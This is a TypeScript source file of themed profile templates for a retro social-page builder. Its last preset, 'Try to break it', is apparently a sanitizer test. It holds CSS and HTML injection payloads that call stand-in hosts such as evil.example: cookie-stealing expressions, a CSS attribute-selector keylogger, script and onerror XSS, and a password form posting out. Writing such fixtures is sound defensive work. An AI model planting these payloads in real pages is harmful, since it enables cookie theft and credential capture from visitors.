
import { containerType } from "../src/containers.js";
import type { ContainerInstance, Layout } from "../src/model.js";

/**
 * Templates write `{name}` where the member's display name goes. `withName` fills it in when a
 * template is loaded, HTML-escaped inside HTML boxes. Box titles keep `{name}`: the renderer fills
 * those in on every view, so they follow a later name change.
 */
export function withName(layout: Layout, name: string): Layout {
  const html = name.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
  const fill = (c: ContainerInstance): ContainerInstance => {
    const specs = containerType(c.type)?.props ?? [];
    const props = c.props ? { ...c.props } : undefined;
    if (props)
      for (const [k, v] of Object.entries(props)) {
        if (typeof v !== "string" || !v.includes("{name}")) continue;
        const kind = specs.find((sp) => sp.key === k)?.kind;
        props[k] = v.replace(/\{name\}/g, kind === "html" ? html : name);
      }
    return { ...c, ...(props ? { props } : {}), ...(c.children ? { children: c.children.map(fill) } : {}) };
  };
  return { ...layout, containers: layout.containers.map(fill) };
}

/**
 * A template ready for this member: `{name}` filled in, and every box (and the boxes inside it)
 * marked as coming from a template. Visitors get no "Steal this!" button for those boxes.
 */
export function templateLayout(layout: Layout, name: string): Layout {
  const mark = (c: ContainerInstance): ContainerInstance => ({ ...c, fromTemplate: true, ...(c.children ? { children: c.children.map(mark) } : {}) });
  const named = withName(layout, name);
  return { ...named, stealMarks: true, containers: named.containers.map(mark) };
}

/** The classic two-column set of boxes most templates start from. */
const classicBoxes = (extra: Partial<Layout> = {}): Layout => ({
  version: 1,
  theme: {},
  containers: [
    { id: "me", type: "header", placement: { column: "full" } },
    { id: "song", type: "music-player", props: { track: "media:song", song: "Helena", artist: "My Chemical Romance", autoplay: true } },
    { id: "contact", type: "contact" },
    { id: "likes", type: "interests", props: { general: "drawing on my converse, staying up way too late", music: "MCR, Taking Back Sunday, The Used, Brand New", movies: "Donnie Darko, Napoleon Dynamite", books: "Perks of Being a Wallflower" } },
    {
      id: "elsewhere",
      type: "links",
      props: {
        items: [
          { label: "my art blog", url: "https://example.org/art" },
          { label: "my zine", url: "https://example.org/zine" },
        ],
      },
    },
    {
      id: "about",
      type: "blurbs",
      placement: { column: "right" },
      props: {
        aboutMe:
          '<p>hi!! im <b>{name}</b> <blink>rawr</blink></p><p>i like drawing, my friends, and screaming along in the car. <font color="#ff66cc">pink is my fav color</font> obviously.</p><p><img src="media:glitter" width="60"> <a href="https://example.org/zine">read my zine</a></p>',
        meet: "<marquee>anyone who knows every word to three cheers for sweet revenge</marquee>",
      },
    },
    { id: "video", type: "embed", placement: { column: "right" }, props: { provider: "youtube", id: "dQw4w9WgXcQ", label: "Click to play my fav video" } },
    { id: "friends", type: "top8", placement: { column: "right" } },
    { id: "wall", type: "comments", placement: { column: "right" }, props: { count: 4 } },
  ],
  ...extra,
});

/** Shorthand for the classic layout with your own boxes. */
const twoColumn = (containers: ContainerInstance[], theme: Layout["theme"], css: string): Layout => ({ version: 1, theme, containers, css });

export const PRESETS: Record<string, { label: string; layout: Layout }> = {
  free: {
    label: "Free placement (drag anything)",
    layout: {
      version: 1,
      canvas: { mode: "free", width: 960 },
      theme: { bg: "#1b0b2e", text: "#f3e8ff", link: "#ff9de2", accent: "#ffd166", "box-bg": "#2a1145", "box-border": "#ff9de2", "title-bg": "#ff4fb3", "title-text": "#ffffff", "label-bg": "#3b1960" },
      containers: [
        { id: "me", type: "header", placement: { x: 0, y: 0, w: 600, h: 200 }, style: { "border-radius": "14px" } },
        { id: "song", type: "music-player", placement: { x: 624, y: 0, w: 336, h: 132, rotate: 2 }, props: { track: "media:song", song: "Helena", artist: "My Chemical Romance" }, style: { background: "linear-gradient(160deg, #3b1960, #2a1145)" } },
        { id: "ticker", type: "marquee", placement: { x: 624, y: 152, w: 336, h: 48 }, props: { text: "~*~ thanks 4 the add!! ~*~ pc4pc ~*~", speed: 5 } },
        { id: "about", type: "blurbs", placement: { x: 0, y: 224, w: 440, h: 300 }, props: {
          aboutMe: "<p>hi!! im <b>{name}</b>. drag me around, resize me, rotate me. <blink>rawr</blink></p><p>everything you do here is saved as a layout and checked like hand-written CSS.</p>",
          meet: "<p>people who still know their friends' top 8 by heart</p>",
        } },
        { id: "sticky", type: "box", title: "note to self", placement: { x: 464, y: 248, w: 220, h: 180, z: 2, rotate: -5 }, props: { html: "<p>buy more sharpies<br>finish the zine<br>call jess back</p>" }, style: { "background-color": "#fff3a8", color: "#3b2f00", "font-family": "Comic Sans MS, cursive", "box-shadow": "0 0 14px #ffd166" } },
        { id: "pic", type: "image", title: "me + the band", placement: { x: 712, y: 224, w: 248, h: 248, rotate: 3 }, props: { src: "media:me", alt: "me" } },
        { id: "friends", type: "top8", placement: { x: 0, y: 548, w: 600, h: 330 } },
        { id: "wall", type: "comments", placement: { x: 624, y: 496, w: 336, h: 382 }, props: { count: 3 } },
      ],
      css: `/* Free placement: every box above has an exact position.
   Drag boxes in the Design tab, or style them here. */
.box { rounded: 10px; }
.box > .title { text-glow: #ff4fb3; }
`,
    },
  },

  classic: {
    label: "Classic 2006 default",
    layout: twoColumn(
      [
        { id: "me", type: "header", placement: { column: "full" } },
        { id: "contact", type: "contact" },
        { id: "song", type: "music-player", title: "{name}'s Profile Song", props: { track: "media:song", song: "", artist: "" } },
        { id: "likes", type: "interests", props: { general: "hanging out, going to shows, staying up too late", music: "whatever's on the radio, plus that one band you've never heard of", movies: "anything with a good soundtrack", television: "reruns", books: "the ones I keep meaning to finish", heroes: "my friends" } },
        { id: "network", type: "box", title: "", placement: { column: "right" }, props: { html: "<p class=\"network\">{name} is in your extended network</p>" } },
        { id: "about", type: "blurbs", placement: { column: "right" }, props: { aboutMe: "<p>Hi, I'm {name}. This is my space - change anything you like.</p>", meet: "<p>Old friends, new friends, and anyone with good music taste.</p>" } },
        { id: "friends", type: "top8", placement: { column: "right" } },
        { id: "wall", type: "comments", placement: { column: "right" }, props: { count: 10 } },
      ],
      { "page-bg": "#ffffff", bg: "#ffffff", text: "#000000", link: "#003399", accent: "#ff6600", "box-bg": "#ffffff", "box-border": "#6699cc", "title-bg": "#6699cc", "title-text": "#ffffff", "label-bg": "#d5e8fb", font: "Verdana, Arial, Helvetica, sans-serif" },
      `/* The look most profiles had before anyone touched the CSS. */
profile {
  font-size: 11px;
  padding: 10px 0;
}

/* Left column: blue title bars. Right column: orange on peach. */
blurbs > .title, top8 > .title, comments > .title {
  background: #ffcc99;
  color: #ff6600;
}

.box > .title { font-size: 11px; }
.box .subtitle { color: #ff6600; font-size: 11px; }

.profile-info .name { font-size: 18px; }
.profile-info .mood b { color: #000; }

.interests-table .label { color: #336699; }

#network { border-width: 1px; }
#network .network {
  margin: 8px 4px;
  font-size: 16px;
  font-weight: bold;
}

.friend-name { font-size: 11px; }
.comment-date { color: #336699; }
`,
    ),
  },

  emo: {
    label: "Scene kid, 2006",
    layout: classicBoxes({
      theme: { bg: "#000", text: "#ddd", link: "#ff66cc", "box-bg": "#111", "box-border": "#ff66cc", "title-bg": "#330033", "label-bg": "#2a0022", accent: "#ff66cc" },
      css: `/* Normal CSS works. So do a few friendly shortcuts. */
body {
  background: #000 url(media:stars);
}

.box {
  rounded: 6px;              /* shortcut for border-radius */
  box-glow: #ff66cc;         /* soft glow around boxes */
}

.box > .title {
  font-family: "Comic Sans MS", cursive;
  text-glow: #ff66cc;
}

/* Box types work as selectors: top8, blurbs, music-player... */
top8 .friend img {
  border: 2px dashed #ff66cc;
  border-radius: 50%;
}

/* And every box you add has an id you can style: #song, #about...
   Want sparkles? Try  glitter: url(media:glitter);  */
#song {
  background: linear-gradient(180deg, #1a0014, #111);
}

#song .song {
  color: #fff;
  font-size: 16px;
  blink: on;
}

.profile-info .name {
  rainbow-text: on;
  font-size: 32px;
}

@media (max-width: 640px) {
  .profile-info .name { font-size: 24px; }
}
`,
    }),
  },

  grid: {
    label: "Drag-and-drop grid",
    layout: {
      version: 1,
      canvas: { mode: "grid", columns: 12, rowHeight: 40, width: 960 },
      theme: { bg: "#e8f4ff", "box-border": "#33ccff", "title-bg": "#33ccff", link: "#0066cc" },
      containers: [
        { id: "me", type: "header", placement: { col: 1, row: 1, colSpan: 7, rowSpan: 4 } },
        { id: "song", type: "music-player", placement: { col: 8, row: 1, colSpan: 5, rowSpan: 3 }, props: { track: "media:song", song: "Sugar, We're Goin Down", artist: "Fall Out Boy" }, style: { background: "linear-gradient(135deg, #33ccff, #0066cc)", color: "#fff" } },
        {
          id: "row",
          type: "group",
          placement: { col: 1, row: 5, colSpan: 12, rowSpan: 4 },
          props: { direction: "row", gap: 8 },
          children: [
            { id: "now", type: "box", title: "Currently", props: { html: "<p><b>Listening:</b> FOB on repeat<br><b>Reading:</b> Hitchhiker's Guide<br><b>Eating:</b> cold pizza</p>" }, style: { flex: "1" } },
            { id: "quote", type: "box", title: "Quote of the day", props: { html: "<blockquote><i>don't panic.</i></blockquote>" }, style: { flex: "1", transform: "rotate(-1.5deg)" } },
            { id: "pic", type: "image", title: "me + the band", props: { src: "media:me", alt: "me" }, style: { flex: "0 0 160px" } },
          ],
        },
        { id: "friends", type: "top8", placement: { col: 1, row: 9, colSpan: 8, rowSpan: 6 } },
        { id: "ticker", type: "marquee", placement: { col: 9, row: 9, colSpan: 4, rowSpan: 1 }, props: { text: "thanks 4 the add!!! ~*~ pc4pc ~*~", speed: 4 } },
        { id: "wall", type: "comments", placement: { col: 9, row: 10, colSpan: 4, rowSpan: 5 }, props: { count: 2 } },
      ],
      css: `/* Grid mode is what a drag-and-drop editor writes:
   each box has a placement and an optional style map.
   You can still add CSS on top. */
.box { border-width: 2px; rounded: 10px; }
#quote { background: #fffbe6; }
`,
    },
  },

  pro: {
    label: "Pro gamer, 2009",
    layout: twoColumn(
      [
        { id: "me", type: "header", placement: { column: "full" } },
        { id: "ticker", type: "marquee", placement: { column: "full" }, props: { text: "+100  HEADSHOT  +100  360 NO SCOPE  +100  QUICKSCOPE  +100  1v1 ME ON RUST  +100  GG NO RE", speed: 8 } },
        { id: "song", type: "music-player", title: "montage music", props: { track: "media:song", song: "dubstep drop #47", artist: "" } },
        { id: "stats", type: "box", title: "career stats", props: { html: "<table class=\"stats\"><tr><td>K/D</td><td><b>4.20</b></td></tr><tr><td>Prestige</td><td><b>10th</b></td></tr><tr><td>Nukes</td><td><b>37</b></td></tr><tr><td>Rage quits</td><td><b>0 (lies)</b></td></tr></table>" } },
        { id: "contact", type: "contact" },
        { id: "likes", type: "interests", props: { general: "quickscoping, sweaty lobbies, energy drinks, cheese dust on the controller", music: "dubstep, airhorns", movies: "my own killcams", heroes: "whoever invented the bunny hop" } },
        { id: "about", type: "blurbs", placement: { column: "right" }, props: { aboutMe: "<p><b>{name}</b> // tryhard since day one. <blink>[REC]</blink></p><p>top of the leaderboard, bottom of the sleep schedule. mic always on.</p>", meet: "<p>anyone who can hit a trickshot off a ladder. the clan is recruiting. no noobs.</p>" } },
        { id: "video", type: "embed", placement: { column: "right" }, props: { provider: "youtube", id: "dQw4w9WgXcQ", label: "▶ WATCH MY SICK MONTAGE (insane clip @ 0:42)" } },
        { id: "friends", type: "top8", title: "{name}'s squad", placement: { column: "right" } },
        { id: "wall", type: "comments", title: "trash talk", placement: { column: "right" }, props: { count: 6 } },
      ],
      { bg: "#0a0a0a", text: "#e8ffe0", link: "#7dff2a", accent: "#ff8a00", "box-bg": "#121212", "box-border": "#7dff2a", "title-bg": "#ff8a00", "title-text": "#0a0a0a", "label-bg": "#1d2a12", font: "Arial, Helvetica, sans-serif" },
      `/* Turn the brightness up. Sponsored by nobody. */
body {
  background:
    repeating-linear-gradient(45deg, rgba(125, 255, 42, 0.06) 0 14px, transparent 14px 28px),
    radial-gradient(circle at 50% 0%, #1f3d0c, #0a0a0a 70%);
}

.box {
  border-width: 2px;
  box-glow: rgba(125, 255, 42, 0.45);
}

.box > .title {
  font-family: Impact, "Arial Black", sans-serif;
  font-size: 15px;
  letter-spacing: 1px;
  text-transform: uppercase;
}

.profile-info .name {
  font-family: Impact, "Arial Black", sans-serif;
  font-size: 40px;
  text-transform: uppercase;
  color: #7dff2a;
  text-shadow: 3px 3px 0 #ff8a00, 0 0 18px #7dff2a;
  animation: wobble 0.6s ease-in-out infinite alternate;
}

@keyframes wobble {
  from { transform: rotate(-2deg) scale(1); }
  to   { transform: rotate(2deg) scale(1.06); }
}

#ticker {
  background: #ff8a00;
  color: #0a0a0a;
  font-family: Impact, "Arial Black", sans-serif;
  font-size: 18px;
  border-color: #0a0a0a;
}

#stats .stats { width: 100%; border-collapse: collapse; }
#stats td { padding: 4px; border-bottom: 1px dashed #2e4a1a; }
#stats b { color: #7dff2a; font-size: 14px; }

.embed-gate summary {
  background: #7dff2a;
  color: #0a0a0a;
  font-family: Impact, "Arial Black", sans-serif;
  font-size: 15px;
  text-align: center;
}

top8 .friend img { border: 2px solid #ff8a00; }
.profile-info .online { color: #7dff2a; }
`,
    ),
  },

  hacker: {
    label: "Hacker terminal",
    layout: twoColumn(
      [
        { id: "me", type: "header", placement: { column: "full" } },
        { id: "boot", type: "box", title: "~/boot.log", placement: { column: "full" }, props: { html: "<p>[ OK ] mounting /dev/feelings<br>[ OK ] bypassing mainframe firewall<br>[ OK ] enhancing... enhancing...<br>[ <b>!!</b> ] access granted. <span class=\"cursor\">I'm in.</span></p>" } },
        { id: "song", type: "music-player", title: "~/audio/loop.wav", props: { track: "media:song", song: "synthwave_hacking_mix_final_v2", artist: "" } },
        { id: "contact", type: "contact", title: "$ ./connect --to {name}" },
        { id: "likes", type: "interests", title: "$ cat interests.conf", props: { general: "green text on black, typing really fast, two people on one keyboard", music: "synthwave, chiptune, dial-up handshake noises", movies: "anything where someone says \"we're in\"", television: "procedurals with a guy in a hoodie", heroes: "whoever wrote the code I copied" } },
        { id: "about", type: "blurbs", title: "$ whoami", placement: { column: "right" }, props: { aboutMe: "<p>&gt; {name}<br>&gt; uid=1337 groups=hackers,night_owls</p><p>I don't break into anything. I just make the screen look like I do.</p>", meet: "<p>&gt; grep -i 'friend' /world | sort --by=vibes</p>" } },
        { id: "friends", type: "top8", title: "$ who", placement: { column: "right" } },
        { id: "wall", type: "comments", title: "$ tail -f comments.log", placement: { column: "right" }, props: { count: 8 } },
      ],
      { bg: "#020602", text: "#5dff8a", link: "#b6ffcb", accent: "#5dff8a", "box-bg": "#031003", "box-border": "#1f7a3a", "title-bg": "#0b2a13", "title-text": "#5dff8a", "label-bg": "#06200c", font: "\"Courier New\", Consolas, monospace" },
      `/* Fake it till you make it. Everything here is plain CSS. */
body {
  background:
    repeating-linear-gradient(0deg, rgba(0, 0, 0, 0.35) 0 1px, transparent 1px 3px),
    radial-gradient(circle at 50% 30%, #062b10, #020602 75%);
}

.box {
  rounded: 2px;
  box-glow: rgba(93, 255, 138, 0.25);
}

.box > .title {
  font-weight: normal;
  border-bottom: 1px solid #1f7a3a;
}

.profile-info .name {
  font-size: 28px;
  text-glow: #5dff8a;
}
.profile-info .name::before { content: "root@"; opacity: 0.6; }

.box, .box p, .box td { text-glow: rgba(93, 255, 138, 0.35); }

.cursor::after {
  content: "\\2588";
  margin-left: 4px;
  blink: on;
}

#boot p { margin: 0; line-height: 1.6; }

.interests-table .label { color: #b6ffcb; }
top8 .friend img { filter: grayscale(1) sepia(1) hue-rotate(70deg) saturate(4); }
`,
    ),
  },

  neon: {
    label: "Neon pop",
    layout: twoColumn(
      [
        { id: "me", type: "header", placement: { column: "full" } },
        { id: "ticker", type: "marquee", placement: { column: "full" }, props: { text: "★ good vibes only ★ turn it up ★ dance like nobody's refreshing ★", speed: 6 } },
        { id: "song", type: "music-player", title: "on repeat", props: { track: "media:song", song: "the song of the summer", artist: "" } },
        { id: "contact", type: "contact" },
        { id: "likes", type: "interests", props: { general: "bright colors, loud playlists, dancing in the kitchen", music: "pop, hyperpop, anything with a key change", movies: "musicals, obviously", heroes: "whoever invented the glow stick" } },
        { id: "about", type: "blurbs", placement: { column: "right" }, props: { aboutMe: "<p>hey hey, it's <b>{name}</b>!</p><p>life's too short for beige. say hi, leave a comment, make my day sparkle.</p>", meet: "<p>people who sing the harmony instead of the melody.</p>" } },
        { id: "friends", type: "top8", placement: { column: "right" } },
        { id: "wall", type: "comments", placement: { column: "right" }, props: { count: 6 } },
      ],
      { bg: "#1a0033", text: "#ffffff", link: "#00f0ff", accent: "#fff200", "box-bg": "#2b0057", "box-border": "#ff2bd6", "title-bg": "#ff2bd6", "title-text": "#ffffff", "label-bg": "#3d0a73", font: "\"Trebuchet MS\", Verdana, sans-serif" },
      `/* Turn everything up to eleven. */
body {
  background:
    radial-gradient(circle at 15% 20%, rgba(255, 43, 214, 0.35), transparent 35%),
    radial-gradient(circle at 85% 30%, rgba(0, 240, 255, 0.3), transparent 35%),
    radial-gradient(circle at 50% 90%, rgba(255, 242, 0, 0.22), transparent 40%),
    #1a0033;
}

.box {
  rounded: 16px;
  border-width: 2px;
  box-glow: #ff2bd6;
}

.box > .title {
  background: linear-gradient(90deg, #ff2bd6, #7a2bff, #00f0ff);
  font-size: 14px;
  letter-spacing: 1px;
  text-transform: uppercase;
}

.profile-info .name {
  font-size: 38px;
  color: #fff;
  text-shadow: 0 0 6px #ff2bd6, 0 0 18px #ff2bd6, 0 0 32px #00f0ff;
}

.box .subtitle { color: #fff200; }

#ticker {
  background: #fff200;
  color: #1a0033;
  font-weight: bold;
  font-size: 16px;
  border-color: #fff200;
}

top8 .friend img {
  border-radius: 50%;
  border: 3px solid #00f0ff;
  box-shadow: 0 0 10px #00f0ff;
}

a:hover { color: #fff200; }
.profile-info .online { color: #fff200; }
`,
    ),
  },

  rainy: {
    label: "Rainy day lo-fi",
    layout: twoColumn(
      [
        { id: "me", type: "header", placement: { column: "full" } },
        { id: "song", type: "music-player", title: "lo-fi beats to write to", props: { track: "media:song", song: "rain on the window", artist: "" } },
        { id: "now", type: "box", title: "right now", props: { html: "<p>☕ tea, going cold<br>☂ rain, all afternoon<br>✎ a notebook with three pages left</p>" } },
        { id: "contact", type: "contact" },
        { id: "likes", type: "interests", props: { general: "slow mornings, window seats, long walks with headphones", music: "lo-fi, jazz piano, anything with vinyl crackle", movies: "quiet films where not much happens", books: "whatever's on the nightstand" } },
        { id: "about", type: "blurbs", placement: { column: "right" }, props: { aboutMe: "<p>hi, I'm {name}.</p><p>this is a quiet corner. pull up a chair, the kettle's on.</p>", meet: "<p>people who don't mind comfortable silence.</p>" } },
        { id: "friends", type: "top8", placement: { column: "right" } },
        { id: "wall", type: "comments", placement: { column: "right" }, props: { count: 6 } },
      ],
      { bg: "#2b313b", text: "#e6e9ef", link: "#f2c38b", accent: "#9fb7d0", "box-bg": "rgba(37, 43, 53, 0.92)", "box-border": "#4a5565", "title-bg": "#3a4352", "title-text": "#e6e9ef", "label-bg": "#323a47", font: "Georgia, \"Times New Roman\", serif" },
      `/* A calm one. Soft colors, gentle rain. */
body {
  background:
    repeating-linear-gradient(105deg, rgba(255, 255, 255, 0.05) 0 1px, transparent 1px 22px),
    linear-gradient(180deg, #3a4352, #2b313b 60%, #232831);
  background-attachment: fixed;
}

.box {
  rounded: 12px;
  box-shadow: 0 6px 18px rgba(0, 0, 0, 0.25);
}

.box > .title {
  font-weight: normal;
  font-style: italic;
  font-size: 13px;
  letter-spacing: 0.5px;
}

.profile-info .name {
  font-size: 26px;
  font-weight: normal;
  letter-spacing: 1px;
}

.box .subtitle { font-style: italic; }
#now p { margin: 0; line-height: 1.8; }
top8 .friend img { border-radius: 8px; filter: saturate(0.7); }
.profile-info .online { color: #a8d5b0; }
`,
    ),
  },

  attack: {
    label: "Try to break it",
    layout: classicBoxes({
      css: `/* Every rule below is an attack. Check the Messages tab. */
@import url(https://evil.example/steal.css);
body { background: url(javascript:alert(1)); }
.box { behavior: url(https://evil.example/x.htc); }
.box { width: expression(alert(document.cookie)); }
.box { background: u\\72l(https://evil.example/escaped.png); }
.box { --x: url(https://tracker.example/pixel.gif); background-image: var(--x); }
p::after { content: "</style><script>alert(1)</script>"; }
input[value^="a"] { background: url(https://evil.example/keylog?a); }
.box .title { color: hotpink; }   /* this one is fine and stays */
`,
      containers: [
        { id: "about", type: "blurbs", props: {
          aboutMe: '<img src=x onerror="alert(1)"><script>alert(1)</script><iframe src="https://evil.example"></iframe><a href="javascript:alert(1)">click me</a><form action="https://evil.example"><input name=pw></form><p style="color:red;background:url(https://tracker.example/p.gif)">still styled, image copied</p>',
          meet: '<a href="https://bit.ly/stickershop">shortened store link</a> and <a href="https://example.org/art">a normal link</a>',
        } },
        { id: "video", type: "embed", props: { provider: "youtube", id: 'x" onload="alert(1)' } },
        { id: "Bad Id!", type: "box" },
      ],
    }),
  },
};
